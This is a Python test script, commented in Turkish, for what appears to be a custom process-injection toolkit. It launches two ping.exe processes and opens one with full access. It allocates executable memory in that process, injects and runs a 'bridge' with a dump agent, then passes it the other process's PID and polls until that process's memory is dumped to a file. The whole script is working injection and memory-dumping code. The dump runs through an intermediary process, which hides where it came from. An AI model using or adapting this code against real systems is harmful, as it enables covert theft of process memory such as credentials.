"""Kopru testi: sonuc yuvasini okuyarak nerede durdugunu gosterir."""
import ctypes
import os
import struct
import subprocess as sp
import sys
import time

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, REPO)
import manual_map as mm
import ko_bridge as kb

GOPROBE = os.path.expandvars(r"%USERPROFILE%\AppData\Local\Temp\opencode\goprobe")
DUMP = r"C:\Temp\botrun\sandbox_agent.bin"
k = mm._kernel()


def main():
    for f in (DUMP,):
        if os.path.exists(f):
            os.remove(f)
    target = sp.Popen([r"C:\Windows\SysWOW64\ping.exe", "-n", "60", "127.0.0.1"],
                      stdin=sp.DEVNULL, stdout=sp.DEVNULL, stderr=sp.DEVNULL)
    ancestor = sp.Popen([r"C:\Windows\SysWOW64\ping.exe", "-n", "60", "127.0.0.1"],
                        stdin=sp.DEVNULL, stdout=sp.DEVNULL, stderr=sp.DEVNULL)
    time.sleep(1.2)
    print(f"hedef={target.pid} atas={ancestor.pid}")

    bases = kb.module_bases_32(["kernel32.dll", "kernelbase.dll",
                                "user32.dll", "win32u.dll"])
    api = kb.kernel32_api_addresses(bases)
    agent, _ = kb.build_dump_agent(0, 0x20000, DUMP, api)
    blob = kb.build_bridge_blob(api, agent)

    h = k.OpenProcess(0x1FFFFF, False, ancestor.pid)
    base = k.VirtualAllocEx(h, None, len(blob) + 0x1000, 0x3000, 0x40)
    mm._write(k, h, base, blob)
    kb.run_code_at(ancestor.pid, base)
    print(f"kopru calistirildi (base={base:#x})")

    time.sleep(0.3)
    mm._write(k, h, base + kb.BRIDGE_PID_OFF, struct.pack("<I", target.pid))
    print(f"pid yazildi (yuva {base + kb.BRIDGE_PID_OFF:#x})")

    for i in range(10):
        time.sleep(0.5)
        try:
            res = mm._read(k, h, base + kb.BRIDGE_RESULT_OFF, 32)
            vals = struct.unpack("<IIIIIII", res[:28])
            pid_s, written, thread, hproc, remote = vals[:5]
            snap, first = vals[5], vals[6]
        except Exception:
            pid_s = written = thread = hproc = remote = snap = first = None
        exists = os.path.exists(DUMP)
        print(f"  t+{i*0.5:.1f}s snap=0x{(snap or 0):x} first={(first or 0)} "
              f"pid={pid_s} h=0x{(hproc or 0):x} remote=0x{(remote or 0):x} "
              f"yazilan={written} thread=0x{(thread or 0):x} dump={exists}")
        if exists:
            print(f"  AJAN CIKTI: {os.path.getsize(DUMP)} bayt")
            break
    k.CloseHandle(h)
    for p in (target, ancestor):
        try:
            p.terminate()
        except Exception:
            pass


if __name__ == "__main__":
    main()
